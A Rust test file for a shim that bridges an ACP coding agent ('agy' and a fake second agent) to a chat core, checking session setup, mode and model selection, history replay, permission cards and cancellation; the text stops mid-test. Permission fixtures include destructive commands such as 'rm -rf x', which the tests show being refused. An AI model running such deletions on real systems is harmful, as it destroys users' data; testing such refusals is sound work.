//! The ACP shim on lines as `agy acp` wrote them (ANTIGRAVITY-FACTS §11's probe), and on a second
//! agent of the spec's shapes with other ids, which no line of the shim names.

use super::*;

const SESSION: &str = "d4e7d47b-f7d4-4f05-a0ff-78d7405b4149";

fn agy(opening: Opening, mode: &str, model: Option<&str>) -> Shim {
    Shim::new(Setup { profile: Profile::antigravity(), opening, cwd: "/work".into(), model: model.map(str::to_string), mode: mode.into(), history: true, version: "1.0.0".into() })
}

/// A second ACP agent: its own mode ids, its model set through a config option, its options' ids
/// its own, a command named by its call's title alone.
fn fake(opening: Opening, mode: &str, model: Option<&str>) -> Shim {
    let profile = Profile {
        agent: "fake".into(),
        args: vec!["serve".into()],
        modes: vec![("normal".into(), "yolo".into()), ("asks".into(), "careful".into())],
        model_option: Some("model".into()),
        command_field: None,
        note_field: None,
        mcp_fields: None,
        prefixes: Vec::new(),
        tools: Vec::new(),
        oldest: None,
        careful: None,
        planning: None,
        papers: None,
        waits_field: None,
        approved: String::new(),
        place: None,
    };
    Shim::new(Setup { profile, opening, cwd: "/work".into(), model: model.map(str::to_string), mode: mode.into(), history: true, version: "1.0.0".into() })
}

fn agent_lines(out: &[Out]) -> Vec<&Value> {
    out.iter().filter_map(|line| if let Out::Agent(line) = line { Some(line) } else { None }).collect()
}

fn core_lines(out: &[Out]) -> Vec<&Value> {
    out.iter().filter_map(|line| if let Out::Core(line) = line { Some(line) } else { None }).collect()
}

fn sent<'a>(out: &'a [Out], method: &str) -> Option<&'a Value> {
    agent_lines(out).into_iter().find(|line| line["method"] == method)
}

fn told<'a>(out: &'a [Out], kind: &str) -> Vec<&'a Value> {
    core_lines(out).into_iter().filter(|line| line["type"] == kind).collect()
}

fn update(update: Value) -> Value {
    json!({ "jsonrpc": "2.0", "method": "session/update", "params": { "sessionId": SESSION, "update": update } })
}

fn reply(id: &Value, result: Value) -> Value {
    json!({ "jsonrpc": "2.0", "id": id, "result": result })
}

fn init() -> Value {
    json!({ "type": "control_request", "request_id": "init-1", "request": { "subtype": "initialize" } })
}

fn agy_initialized() -> Value {
    json!({ "protocolVersion": 1, "agentCapabilities": { "loadSession": true, "promptCapabilities": { "image": true, "audio": true, "embeddedContext": true }, "sessionCapabilities": { "resume": {}, "load": {}, "fork": {} } }, "agentInfo": { "name": "Antigravity ACP Server", "version": "1.6.4" } })
}

fn agy_opened() -> Value {
    json!({
        "sessionId": SESSION,
        "models": { "availableModels": [{ "modelId": "gemini-helium-high", "name": "Gemini Helium (High)" }, { "modelId": "gemini-4-hydrogen-low", "name": "Gemini Hydrogen (Low)" }], "currentModelId": "gemini-helium-high" },
        "modes": { "currentModeId": "default", "availableModes": [{ "id": "default", "name": "Default" }, { "id": "accept-edits", "name": "Accept edits" }, { "id": "auto", "name": "Auto" }, { "id": "plan", "name": "Plan" }] },
    })
}

/// Every request of `out` that sets the session up is answered as the agent answers it.
fn settings_taken(shim: &mut Shim, out: &[Out]) -> Vec<Out> {
    let mut all = Vec::new();
    for line in agent_lines(out) {
        if line["method"] != "session/prompt" && line.get("id").is_some() && line.get("method").is_some() {
            all.extend(shim.heard_agent(reply(&line["id"], json!({}))));
        }
    }
    all
}

/// The shim opened on a new session and ready.
fn ready_agy(mode: &str) -> Shim {
    let mut shim = agy(Opening::New, mode, None);
    let out = shim.heard_core(init());
    let out = shim.heard_agent(reply(&sent(&out, "initialize").unwrap()["id"], agy_initialized()));
    let out = shim.heard_agent(reply(&sent(&out, "session/new").unwrap()["id"], agy_opened()));
    settings_taken(&mut shim, &out);
    assert!(shim.ready);
    shim
}

fn message(text: &str) -> Value {
    json!({ "type": "user", "uuid": "u-1", "message": { "role": "user", "content": [{ "type": "text", "text": text }] } })
}

fn answer(card: &str, behavior: &str, interrupt: bool) -> Value {
    json!({ "type": "control_response", "response": { "subtype": "success", "request_id": card, "response": { "behavior": behavior, "interrupt": interrupt } } })
}

fn state_of(out: &[Out]) -> Option<String> {
    told(out, "system").into_iter().rfind(|frame| frame["subtype"] == "session_state_changed").map(|frame| frame["state"].as_str().unwrap_or_default().to_string())
}

#[test]
fn a_new_session_is_set_to_the_mode_and_the_model_asked_for_before_the_core_hears_of_it() {
    let mut shim = agy(Opening::New, "normal", Some("gemini-4-hydrogen-low"));
    let out = shim.heard_core(init());
    let first = sent(&out, "initialize").unwrap();
    assert_eq!(first["params"]["protocolVersion"], 1);
    let out = shim.heard_agent(reply(&first["id"], agy_initialized()));
    let open = sent(&out, "session/new").unwrap();
    assert_eq!(open["params"]["cwd"], "/work");
    assert_eq!(open["params"]["mcpServers"], json!([]));
    assert_eq!(open["params"]["_meta"]["antigravity"]["systemPrompt"]["append"], PLACE, "agy is told that the user reads it in Pitwall's chat");
    let out = shim.heard_agent(reply(&open["id"], agy_opened()));
    // Normal is agy's own `auto`: ACP opens every session in `default`.
    assert_eq!(sent(&out, "session/set_mode").unwrap()["params"]["modeId"], "auto");
    assert_eq!(sent(&out, "session/set_model").unwrap()["params"]["modelId"], "gemini-4-hydrogen-low");
    assert!(told(&out, "control_response").is_empty(), "nothing is told before both are set");
    let out = settings_taken(&mut shim, &out);
    let response = &told(&out, "control_response")[0]["response"];
    assert_eq!(response["subtype"], "success");
    assert_eq!(response["response"]["current_permission_mode"], "normal");
    assert_eq!(response["response"]["capabilities"], json!(["acp", "antigravity"]));
    assert_eq!(response["response"]["models"][1]["value"], "gemini-4-hydrogen-low");
    let init = told(&out, "system").into_iter().find(|frame| frame["subtype"] == "init").unwrap();
    assert_eq!(init["session_id"], SESSION);
    assert_eq!(init["model"], "gemini-4-hydrogen-low");
}

#[test]
fn an_agent_of_another_protocol_version_is_refused() {
    let mut shim = agy(Opening::New, "normal", None);
    let out = shim.heard_core(init());
    let out = shim.heard_agent(reply(&sent(&out, "initialize").unwrap()["id"], json!({ "protocolVersion": 2 })));
    assert!(sent(&out, "session/new").is_none());
    assert_eq!(told(&out, "control_response")[0]["response"]["subtype"], "error");
}

#[test]
fn a_loaded_conversation_is_replayed_into_its_past_and_set_to_its_mode_again() {
    let mut shim = agy(Opening::Load(SESSION.into()), "plan", None);
    let out = shim.heard_core(init());
    let out = shim.heard_agent(reply(&sent(&out, "initialize").unwrap()["id"], agy_initialized()));
    let load = sent(&out, "session/load").unwrap().clone();
    assert_eq!(load["params"]["sessionId"], SESSION);
    assert_eq!(load["params"]["_meta"]["antigravity"]["systemPrompt"]["append"], PLACE);
    let replay = [
        json!({ "sessionUpdate": "user_message_chunk", "content": { "type": "text", "text": "Create a file named a.txt containing hi." } }),
        json!({ "sessionUpdate": "tool_call", "toolCallId": "call_1", "name": "write_file", "status": "completed", "kind": "edit", "title": "File a.txt", "locations": [{ "path": "/work/a.txt" }], "rawInput": { "Path": "/work/a.txt", "Content": "hi" }, "rawOutput": {}, "content": [{ "type": "diff", "path": "/work/a.txt", "newText": "hi" }] }),
        json!({ "sessionUpdate": "agent_message_chunk", "content": { "type": "text", "text": "Created a.txt." }, "messageId": "step-3" }),
        json!({ "sessionUpdate": "user_message_chunk", "content": { "type": "text", "text": "/plan" } }),
        json!({ "sessionUpdate": "user_message_chunk", "content": { "type": "text", "text": " In c.txt change two to TWO." } }),
        json!({ "sessionUpdate": "agent_thought_chunk", "content": { "type": "text", "text": "Thinking it over." }, "messageId": "step-25" }),
        json!({ "sessionUpdate": "tool_call", "toolCallId": "call_2", "name": "run_command", "status": "completed", "kind": "execute", "title": "echo hi", "rawInput": { "CommandLine": "echo hi", "toolSummary": "Echo hi" }, "rawOutput": { "output": "hi\n", "exit_code": 0 }, "content": [{ "type": "content", "content": { "type": "text", "text": "hi\n" } }] }),
    ];
    for each in replay {
        let out = shim.heard_agent(update(each));
        assert!(core_lines(&out).is_empty(), "nothing of the replay streams");
    }
    let mut opened = agy_opened();
    opened.as_object_mut().unwrap().remove("sessionId");
    let out = shim.heard_agent(reply(&load["id"], opened));
    // Neither the mode nor the model is kept with a conversation: the mode is told again.
    assert_eq!(sent(&out, "session/set_mode").unwrap()["params"]["modeId"], "plan");
    let out = settings_taken(&mut shim, &out);
    let history = core_lines(&out).into_iter().find(|frame| frame["kind"] == "history").unwrap();
    let frames = history["frames"].as_array().unwrap();
    let words: Vec<&Value> = frames.iter().filter(|frame| frame["type"] == "user" && frame["message"]["content"][0]["type"] == "text").map(|frame| &frame["message"]["content"][0]["text"]).collect();
    assert_eq!(words, [&json!("Create a file named a.txt containing hi."), &json!("In c.txt change two to TWO.")]);
    let calls: Vec<&Value> = frames.iter().filter(|frame| frame["type"] == "assistant").flat_map(|frame| frame["message"]["content"].as_array().unwrap()).collect();
    assert_eq!(calls[0]["name"], "Write");
    assert_eq!(calls[1]["text"], "Created a.txt.");
    assert_eq!(calls[2]["name"], "Bash");
    assert_eq!(calls[2]["input"]["command"], "echo hi");
    assert!(calls.iter().all(|block| block["type"] != "thinking"), "its thinking stays out of the past");
    let made = frames.iter().find(|frame| frame["tool_use_result"]["type"] == "create").unwrap();
    assert_eq!(made["tool_use_result"]["structuredPatch"][0]["lines"], json!(["+hi"]));
    assert_eq!(told(&out, "control_response")[0]["response"]["response"]["current_permission_mode"], "plan");
}

#[test]
fn a_past_longer_than_the_window_takes_keeps_its_last_turns() {
    let mut shim = agy(Opening::Load(SESSION.into()), "asks", None);
    let out = shim.heard_core(init());
    let out = shim.heard_agent(reply(&sent(&out, "initialize").unwrap()["id"], agy_initialized()));
    let load = sent(&out, "session/load").unwrap().clone();
    for n in 0..45 {
        shim.heard_agent(update(json!({ "sessionUpdate": "user_message_chunk", "content": { "type": "text", "text": format!("turn {n}") } })));
        shim.heard_agent(update(json!({ "sessionUpdate": "agent_message_chunk", "content": { "type": "text", "text": "ok" }, "messageId": format!("step-{n}") })));
    }
    // Asks is ACP's own `default`, which the agent says it runs: it is set all the same.
    let out = shim.heard_agent(reply(&load["id"], agy_opened()));
    assert_eq!(sent(&out, "session/set_mode").unwrap()["params"]["modeId"], "default");
    assert!(told(&out, "control_response").is_empty(), "nothing is told before the mode is set");
    let out = settings_taken(&mut shim, &out);
    let history = core_lines(&out).into_iter().find(|frame| frame["kind"] == "history").unwrap();
    let users: Vec<&Value> = history["frames"].as_array().unwrap().iter().filter(|frame| frame["type"] == "user").collect();
    assert_eq!(users.len(), HISTORY_TURNS);
    assert_eq!(users[0]["message"]["content"][0]["text"], "turn 5");
    // Kept by its turns for a window that comes back.
    assert_eq!(shim.kept.len(), HISTORY_TURNS);
}

#[test]
fn a_permission_is_a_card_answered_once_and_a_file_written_shows_its_change() {
    let mut shim = ready_agy("asks");
    let out = shim.heard_core(message("Create a.txt with hi."));
    let prompt = sent(&out, "session/prompt").unwrap().clone();
    assert_eq!(prompt["params"]["prompt"], json!([{ "type": "text", "text": "Create a.txt with hi." }]));
    assert_eq!(told(&out, "user")[0]["isReplay"], true);
    assert_eq!(state_of(&out).as_deref(), Some("running"));
    let begun = shim.heard_agent(update(json!({ "sessionUpdate": "tool_call", "toolCallId": "call_9", "name": "write_file", "status": "in_progress", "kind": "edit", "title": "File a.txt", "locations": [{ "path": "/work/a.txt" }], "rawInput": { "Path": "/work/a.txt", "Content": "hi" } })));
    assert!(core_lines(&begun).is_empty(), "an edit is drawn once its change is known");
    let asked = json!({
        "jsonrpc": "2.0", "id": "1", "method": "session/request_permission",
        "params": { "sessionId": SESSION, "toolCall": { "sessionUpdate": "tool_call", "toolCallId": "call_9", "status": "pending", "kind": "edit", "content": [{ "type": "diff", "path": "/work/a.txt", "newText": "hi" }] },
            "options": [{ "optionId": "allow", "name": "Allow", "kind": "allow_once" }, { "optionId": "always", "name": "Always", "kind": "allow_always" }, { "optionId": "deny", "name": "Deny", "kind": "reject_once" }] },
    });
    let out = shim.heard_agent(asked);
    let card = &told(&out, "control_request")[0];
    let id = card["request_id"].as_str().unwrap().to_string();
    assert!(id.starts_with("acp-"));
    assert_eq!(card["request"]["tool_name"], "Write");
    assert_eq!(card["request"]["input"]["content"], "hi");
    assert!(card["request"].get("permission_suggestions").is_none(), "no always is offered");
    assert_eq!(told(&out, "assistant")[0]["message"]["content"][0]["name"], "Write");
    assert_eq!(state_of(&out).as_deref(), Some("requires_action"));
    let out = shim.heard_core(answer(&id, "allow", false));
    assert_eq!(agent_lines(&out)[0], &json!({ "jsonrpc": "2.0", "id": "1", "result": { "outcome": { "outcome": "selected", "optionId": "allow" } } }));
    assert_eq!(state_of(&out).as_deref(), Some("running"));
    let out = shim.heard_agent(update(json!({ "sessionUpdate": "tool_call_update", "toolCallId": "call_9", "status": "completed", "rawOutput": {}, "content": [{ "type": "diff", "path": "/work/a.txt", "newText": "hi" }] })));
    let result = &told(&out, "user")[0];
    assert_eq!(result["message"]["content"][0]["tool_use_id"], "call_9");
    assert_eq!(result["tool_use_result"]["type"], "create");
    shim.heard_agent(update(json!({ "sessionUpdate": "agent_message_chunk", "content": { "type": "text", "text": "Created." }, "messageId": "step-3" })));
    shim.heard_agent(update(json!({ "sessionUpdate": "usage_update", "used": 13067, "size": 1048576 })));
    let out = shim.heard_agent(reply(&prompt["id"], json!({ "stopReason": "end_turn", "usage": { "inputTokens": 15232, "outputTokens": 149, "cachedReadTokens": 10688, "cachedWriteTokens": 0 } })));
    let said = told(&out, "assistant").into_iter().find(|frame| frame["message"]["content"][0]["type"] == "text").unwrap();
    assert_eq!(said["message"]["content"][0]["text"], "Created.");
    assert_eq!(said["message"]["usage"]["input_tokens"], 13067);
    let end = &told(&out, "result")[0];
    assert_eq!(end["subtype"], "success");
    assert_eq!(end["usage"]["output_tokens"], 149);
    assert_eq!(end["modelUsage"]["gemini-helium-high"]["contextWindow"], 1048576);
    assert_eq!(state_of(&out).as_deref(), Some("idle"));
}

#[test]
fn a_change_refused_ends_the_turn_as_the_agent_ends_it() {
    let mut shim = ready_agy("asks");
    let prompt = sent(&shim.heard_core(message("Change a.txt to hi bye.")), "session/prompt").unwrap().clone();
    let asked = json!({
        "jsonrpc": "2.0", "id": "2", "method": "session/request_permission",
        "params": { "sessionId": SESSION, "toolCall": { "toolCallId": "call_2", "status": "pending", "kind": "edit", "title": "File a.txt", "content": [{ "type": "diff", "path": "/work/a.txt", "oldText": "one\nhi\nthree", "newText": "one\nhi bye\nthree" }] },
            "options": [{ "optionId": "allow", "kind": "allow_once" }, { "optionId": "deny", "kind": "reject_once" }] },
    });
    let out = shim.heard_agent(asked);
    let card = told(&out, "control_request")[0]["request_id"].as_str().unwrap().to_string();
    let input = &told(&out, "control_request")[0]["request"]["input"];
    assert_eq!(input["old_string"], "hi");
    assert_eq!(input["new_string"], "hi bye");
    let out = shim.heard_core(answer(&card, "deny", false));
    assert_eq!(agent_lines(&out)[0]["result"]["outcome"]["optionId"], "deny");
    // A No ends the turn, should the agent go on.
    assert_eq!(sent(&out, "session/cancel").unwrap()["params"]["sessionId"], SESSION);
    let out = shim.heard_agent(update(json!({ "sessionUpdate": "tool_call_update", "toolCallId": "call_2", "status": "failed", "rawOutput": "user denied permission" })));
    let refused = &told(&out, "user")[0]["message"]["content"][0];
    assert_eq!(refused["is_error"], true);
    assert_eq!(refused["content"], "user denied permission");
    let out = shim.heard_agent(reply(&prompt["id"], json!({ "stopReason": "end_turn" })));
    assert_eq!(told(&out, "result")[0]["subtype"], "success");
    assert_eq!(state_of(&out).as_deref(), Some("idle"));
}

#[test]
fn stop_cancels_the_turn_and_answers_the_card_cancelled() {
    let mut shim = ready_agy("asks");
    let prompt = sent(&shim.heard_core(message("Run sleep 30")), "session/prompt").unwrap().clone();
    let asked = json!({
        "jsonrpc": "2.0", "id": "4", "method": "session/request_permission",
        "params": { "sessionId": SESSION, "toolCall": { "toolCallId": "call_4", "name": "run_command", "status": "pending", "kind": "execute", "title": "sleep 30", "rawInput": { "CommandLine": "sleep 30", "toolSummary": "Sleep for 30 seconds" } },
            "options": [{ "optionId": "allow", "kind": "allow_once" }, { "optionId": "deny", "kind": "reject_once" }] },
    });
    let out = shim.heard_agent(asked);
    let id = told(&out, "control_request")[0]["request_id"].clone();
    let card = &told(&out, "control_request")[0]["request"];
    assert_eq!(card["tool_name"], "Bash");
    assert_eq!(card["input"]["command"], "sleep 30");
    assert_eq!(card["input"]["description"], "Sleep for 30 seconds");
    let out = shim.heard_core(json!({ "type": "control_request", "request_id": "stop-1", "request": { "subtype": "interrupt" } }));
    assert_eq!(sent(&out, "session/cancel").unwrap()["params"]["sessionId"], SESSION);
    assert!(agent_lines(&out).iter().any(|line| line["id"] == "4" && line["result"]["outcome"]["outcome"] == "cancelled"));
    assert_eq!(told(&out, "control_cancel_request")[0]["request_id"], id);
    shim.heard_agent(update(json!({ "sessionUpdate": "tool_call_update", "toolCallId": "call_4", "status": "failed", "rawOutput": { "output": "" } })));
    let out = shim.heard_agent(reply(&prompt["id"], json!({ "stopReason": "cancelled" })));
    assert_eq!(told(&out, "user")[0]["message"]["content"][0]["text"], "[Request interrupted by user]");
    let end = &told(&out, "result")[0];
    assert_eq!(end["subtype"], "error_during_execution");
    assert_eq!(end["terminal_reason"], "aborted_streaming");
    assert!(told(&out, "control_response").iter().any(|frame| frame["response"]["request_id"] == "stop-1"));
}

#[test]
fn messages_sent_during_a_turn_go_as_the_next_one() {
    let mut shim = ready_agy("asks");
    let prompt = sent(&shim.heard_core(message("first")), "session/prompt").unwrap().clone();
    let out = shim.heard_core(json!({ "type": "user", "uuid": "u-2", "message": { "role": "user", "content": [{ "type": "text", "text": "second" }] } }));
    assert!(agent_lines(&out).is_empty(), "ACP has no way into a turn under way");
    let out = shim.heard_agent(reply(&prompt["id"], json!({ "stopReason": "end_turn" })));
    assert_eq!(sent(&out, "session/prompt").unwrap()["params"]["prompt"][0]["text"], "second");
}

#[test]
fn a_command_that_waits_beside_a_message_goes_alone() {
    let say = |uuid: &str, text: &str| json!({ "type": "user", "uuid": uuid, "message": { "role": "user", "content": [{ "type": "text", "text": text }] } });
    let texts = |prompt: &Value| prompt["params"]["prompt"].as_array().unwrap().iter().filter_map(|block| block["text"].as_str()).map(str::to_owned).collect::<Vec<_>>();
    let mut shim = ready_agy("asks");
    let mut prompt = sent(&shim.heard_core(message("first")), "session/prompt").unwrap().clone();
    shim.heard_core(say("u-2", "second"));
    shim.heard_core(say("u-3", "/compact"));
    shim.heard_core(say("u-4", "third"));
    for text in ["second", "/compact", "third"] {
        let out = shim.heard_agent(reply(&prompt["id"], json!({ "stopReason": "end_turn" })));
        prompt = sent(&out, "session/prompt").unwrap().clone();
        assert_eq!(texts(&prompt), [text], "the agent runs a command only when nothing stands beside it");
    }
}

#[test]
fn a_question_comes_as_text_and_ends_the_turn() {
    let mut shim = ready_agy("normal");
    let prompt = sent(&shim.heard_core(message("ask me red or blue")), "session/prompt").unwrap().clone();
    shim.heard_agent(update(json!({ "sessionUpdate": "tool_call", "toolCallId": "call_q", "name": "ask_question", "status": "pending", "kind": "other", "title": "Run ask_question", "rawInput": { "questions": [] } })));
    let out = shim.heard_agent(update(json!({ "sessionUpdate": "agent_message_chunk", "content": { "type": "text", "text": "\nred or blue\n" } })));
    assert_eq!(told(&out, "stream_event")[0]["event"]["type"], "message_start");
    let out = shim.heard_agent(reply(&prompt["id"], json!({ "stopReason": "end_turn" })));
    let said = told(&out, "assistant").into_iter().find(|frame| frame["message"]["content"][0]["type"] == "text").unwrap();
    assert_eq!(said["message"]["content"][0]["text"], "\nred or blue\n");
    // The call left waiting for the answer is closed with the turn, not left running.
    assert!(told(&out, "user").iter().any(|frame| frame["message"]["content"][0]["tool_use_id"] == "call_q"));
}

#[test]
fn a_second_agent_runs_through_the_same_shim_by_its_own_ids() {
    let mut shim = fake(Opening::New, "normal", Some("m2"));
    let out = shim.heard_core(init());
    let out = shim.heard_agent(reply(&sent(&out, "initialize").unwrap()["id"], json!({ "protocolVersion": 1, "agentCapabilities": { "loadSession": true }, "agentInfo": { "name": "Fake", "version": "0.1" } })));
    let open = sent(&out, "session/new").unwrap().clone();
    let opened = json!({
        "sessionId": SESSION,
        "modes": { "currentModeId": "careful", "availableModes": [{ "id": "careful" }, { "id": "yolo" }] },
        "configOptions": [{ "id": "model", "type": "select", "currentValue": "m1", "options": [{ "value": "m1", "name": "One" }, { "value": "m2", "name": "Two" }] }],
    });
    let out = shim.heard_agent(reply(&open["id"], opened));
    assert_eq!(sent(&out, "session/set_mode").unwrap()["params"]["modeId"], "yolo");
    let option = sent(&out, "session/set_config_option").unwrap();
    assert_eq!(option["params"]["configId"], "model");
    assert_eq!(option["params"]["value"], "m2");
    let out = settings_taken(&mut shim, &out);
    let response = &told(&out, "control_response")[0]["response"]["response"];
    assert_eq!(response["capabilities"], json!(["acp", "fake"]));
    assert_eq!(response["models"][1]["displayName"], "Two");

    let prompt = sent(&shim.heard_core(message("list the folder")), "session/prompt").unwrap().clone();
    let asked = json!({
        "jsonrpc": "2.0", "id": 7, "method": "session/request_permission",
        "params": { "sessionId": SESSION, "toolCall": { "toolCallId": "t1", "status": "pending", "kind": "execute", "title": "ls -la" },
            "options": [{ "optionId": "proceed_always", "kind": "allow_always" }, { "optionId": "proceed", "kind": "allow_once" }, { "optionId": "halt", "kind": "reject_once" }] },
    });
    let out = shim.heard_agent(asked);
    let card = &told(&out, "control_request")[0];
    assert_eq!(card["request"]["tool_name"], "Bash");
    assert_eq!(card["request"]["input"]["command"], "ls -la");
    assert_eq!(card["request"]["agent"], "fake");
    let out = shim.heard_core(answer(card["request_id"].as_str().unwrap(), "allow", false));
    assert_eq!(agent_lines(&out)[0]["result"]["outcome"]["optionId"], "proceed");

    let out = shim.heard_agent(update(json!({ "sessionUpdate": "tool_call", "toolCallId": "t2", "status": "completed", "kind": "edit", "title": "b.txt", "content": [{ "type": "diff", "path": "/work/b.txt", "oldText": "a\nb\nc", "newText": "a\nB\nc" }] })));
    let patch = &told(&out, "user")[0]["tool_use_result"]["structuredPatch"][0];
    assert_eq!(patch["lines"], json!(["-b", "+B"]));
    assert_eq!(patch["oldStart"], 2);
    let asked = json!({ "jsonrpc": "2.0", "id": 8, "method": "session/request_permission", "params": { "sessionId": SESSION, "toolCall": { "toolCallId": "t3", "kind": "execute", "title": "rm x" }, "options": [{ "optionId": "proceed", "kind": "allow_once" }, { "optionId": "halt", "kind": "reject_once" }] } });
    let card = told(&shim.heard_agent(asked), "control_request")[0]["request_id"].as_str().unwrap().to_string();
    let out = shim.heard_core(answer(&card, "deny", false));
    assert_eq!(agent_lines(&out)[0]["result"]["outcome"]["optionId"], "halt");
    let out = shim.heard_agent(reply(&prompt["id"], json!({ "stopReason": "end_turn" })));
    assert_eq!(told(&out, "result")[0]["subtype"], "success");

    // Its conversation opened again is replayed into the past the same way.
    let mut again = fake(Opening::Load(SESSION.into()), "asks", None);
    let out = again.heard_core(init());
    let out = again.heard_agent(reply(&sent(&out, "initialize").unwrap()["id"], json!({ "protocolVersion": 1, "agentCapabilities": { "loadSession": true } })));
    let load = sent(&out, "session/load").unwrap().clone();
    again.heard_agent(update(json!({ "sessionUpdate": "user_message_chunk", "content": { "type": "text", "text": "list the folder" } })));
    again.heard_agent(update(json!({ "sessionUpdate": "agent_message_chunk", "content": { "type": "text", "text": "done" } })));
    let out = again.heard_agent(reply(&load["id"], json!({ "modes": { "currentModeId": "careful", "availableModes": [{ "id": "careful" }, { "id": "yolo" }] } })));
    assert_eq!(sent(&out, "session/set_mode").unwrap()["params"]["modeId"], "careful");
    let out = settings_taken(&mut again, &out);
    let history = core_lines(&out).into_iter().find(|frame| frame["kind"] == "history").unwrap();
    assert_eq!(history["frames"][0]["message"]["content"][0]["text"], "list the folder");
    assert_eq!(history["frames"][1]["message"]["content"][0]["text"], "done");
}

#[test]
fn an_agent_that_offers_no_answer_once_is_refused_at_once() {
    let mut shim = ready_agy("asks");
    shim.heard_core(message("go"));
    let asked = json!({ "jsonrpc": "2.0", "id": "5", "method": "session/request_permission", "params": { "sessionId": SESSION, "toolCall": { "toolCallId": "c", "kind": "execute", "title": "rm -rf x" }, "options": [{ "optionId": "always", "kind": "allow_always" }, { "optionId": "no", "kind": "reject_once" }] } });
    let out = shim.heard_agent(asked);
    assert!(told(&out, "control_request").is_empty());
    assert_eq!(agent_lines(&out)[0]["result"]["outcome"]["optionId"], "no");
    assert!(sent(&out, "session/cancel").is_some(), "its turn ends as a No ends it");
}

/// Test 2: the mode and a model picked are set before any prompt goes, and a chat whose agent
/// doesn't offer or take them doesn't start, so nothing runs in a mode no one picked.
#[test]
fn a_mode_or_a_model_the_agent_wont_take_starts_no_chat() {
    let opened_without = |mode: &str| {
        let mut opened = agy_opened();
        let offered: Vec<Value> = opened["modes"]["availableModes"].as_array().unwrap().iter().filter(|each| each["id"] != mode).cloned().collect();
        opened["modes"]["availableModes"] = Value::Array(offered);
        opened
    };
    let open = |mode: &str, model: Option<&str>| {
        let mut shim = agy(Opening::New, mode, model);
        let out = shim.heard_core(init());
        let out = shim.heard_agent(reply(&sent(&out, "initialize").unwrap()["id"], agy_initialized()));
        let new = sent(&out, "session/new").unwrap().clone();
        (shim, new)
    };
    // Plan isn't offered: no chat, and the message written meanwhile never goes.
    let (mut shim, new) = open("plan", None);
    assert!(agent_lines(&shim.heard_core(message("go"))).is_empty());
    let out = shim.heard_agent(reply(&new["id"], opened_without("plan")));
    assert_eq!(told(&out, "control_response")[0]["response"]["subtype"], "error");
    assert!(sent(&out, "session/set_mode").is_none() && sent(&out, "session/prompt").is_none());

    // Offered, refused: the same.
    let (mut shim, new) = open("asks", None);
    let out = shim.heard_agent(reply(&new["id"], agy_opened()));
    let set = sent(&out, "session/set_mode").unwrap().clone();
    assert!(agent_lines(&shim.heard_core(message("go"))).is_empty(), "no prompt before the mode is set");
    let out = shim.heard_agent(json!({ "jsonrpc": "2.0", "id": set["id"], "error": { "code": -32603, "message": "no" } }));
    assert_eq!(told(&out, "control_response")[0]["response"]["subtype"], "error");
    assert!(sent(&out, "session/prompt").is_none());

    // A model it doesn't list, or won't take.
    let (mut shim, new) = open("asks", Some("gemini-gone"));
    let out = shim.heard_agent(reply(&new["id"], agy_opened()));
    assert_eq!(told(&out, "control_response")[0]["response"]["subtype"], "error");
    let (mut shim, new) = open("asks", Some("gemini-4-hydrogen-low"));
    let out = shim.heard_agent(reply(&new["id"], agy_opened()));
    let model = sent(&out, "session/set_model").unwrap().clone();
    let out = shim.heard_agent(json!({ "jsonrpc": "2.0", "id": model["id"], "error": { "code": -32603, "message": "no" } }));
    assert_eq!(told(&out, "control_response")[0]["response"]["subtype"], "error");

    // Taken: the message waiting goes once both are.
    let (mut shim, new) = open("asks", None);
    let out = shim.heard_agent(reply(&new["id"], agy_opened()));
    shim.heard_core(message("go"));
    let out = settings_taken(&mut shim, &out);
    assert_eq!(told(&out, "control_response")[0]["response"]["subtype"], "success");
    assert_eq!(sent(&out, "session/prompt").unwrap()["params"]["prompt"][0]["text"], "go");
}

fn permission(id: Value, call: &str) -> Value {
    json!({ "jsonrpc": "2.0", "id": id, "method": "session/request_permission", "params": { "sessionId": SESSION, "toolCall": { "toolCallId": call, "kind": "execute", "title": "ls" }, "options": [{ "optionId": "allow", "kind": "allow_once" }, { "optionId": "deny", "kind": "reject_once" }] } })
}

/// Test 4: a No refuses once and ends the turn, so nothing else of it runs: the other cards of it
/// close as cancelled, and none of them can be allowed after.
#[test]
fn a_no_ends_the_turn_and_closes_its_other_cards() {
    let mut shim = ready_agy("asks");
    shim.heard_core(message("go"));
    let first = told(&shim.heard_agent(permission(json!("1"), "c1")), "control_request")[0]["request_id"].as_str().unwrap().to_string();
    let second = told(&shim.heard_agent(permission(json!("2"), "c2")), "control_request")[0]["request_id"].as_str().unwrap().to_string();
    let out = shim.heard_core(answer(&first, "deny", false));
    let lines = agent_lines(&out);
    assert_eq!(lines[0], &json!({ "jsonrpc": "2.0", "id": "1", "result": { "outcome": { "outcome": "selected", "optionId": "deny" } } }));
    assert_eq!(lines[1]["method"], "session/cancel");
    assert_eq!(lines[2], &json!({ "jsonrpc": "2.0", "id": "2", "result": { "outcome": { "outcome": "cancelled" } } }));
    assert_eq!(told(&out, "control_cancel_request")[0]["request_id"], second.as_str());
    assert!(agent_lines(&shim.heard_core(answer(&second, "allow", false))).is_empty(), "a card closed is answered by nothing");
}

/// Test 5: requests `7` and `"7"` are two cards, each answered under its own id.
#[test]
fn requests_of_the_same_id_in_two_types_are_two_cards() {
    let mut shim = ready_agy("asks");
    shim.heard_core(message("go"));
    let number = told(&shim.heard_agent(permission(json!(7), "c1")), "control_request")[0]["request_id"].clone();
    let text = told(&shim.heard_agent(permission(json!("7"), "c2")), "control_request")[0]["request_id"].clone();
    assert_ne!(number, text);
    let out = shim.heard_core(answer(number.as_str().unwrap(), "allow", false));
    assert_eq!(agent_lines(&out), [&json!({ "jsonrpc": "2.0", "id": 7, "result": { "outcome": { "outcome": "selected", "optionId": "allow" } } })]);
    assert!(shim.cards.contains_key(text.as_str().unwrap()), "the other stays open");
    // One that comes while a card of its id is open is refused, never put in its place.
    let out = shim.heard_agent(permission(json!("7"), "c3"));
    assert!(told(&out, "control_request").is_empty());
    assert_eq!(agent_lines(&out)[0]["result"]["outcome"]["outcome"], "cancelled");
}

/// Test 6: a chat taken back after a crash that came between a prompt the holder wrote and the
/// checkpoint after it sends that prompt once: the replay holds what it would send until it read
/// the log to where it ended as the core attached, which says whether it was sent.
#[test]
fn a_replay_sends_nothing_the_log_holds_as_sent() {
    let replayed = |logged: bool| -> Vec<Value> {
        let mut shim = ready_agy("asks");
        let first = sent(&shim.heard_core(message("first")), "session/prompt").unwrap().clone();
        assert!(agent_lines(&shim.heard_core(json!({ "type": "user", "uuid": "u-2", "message": { "role": "user", "content": [{ "type": "text", "text": "second" }] } }))).is_empty());
        let next = shim.next;
        let snapshot = shim.snapshot();
        let setup = shim.setup.clone();
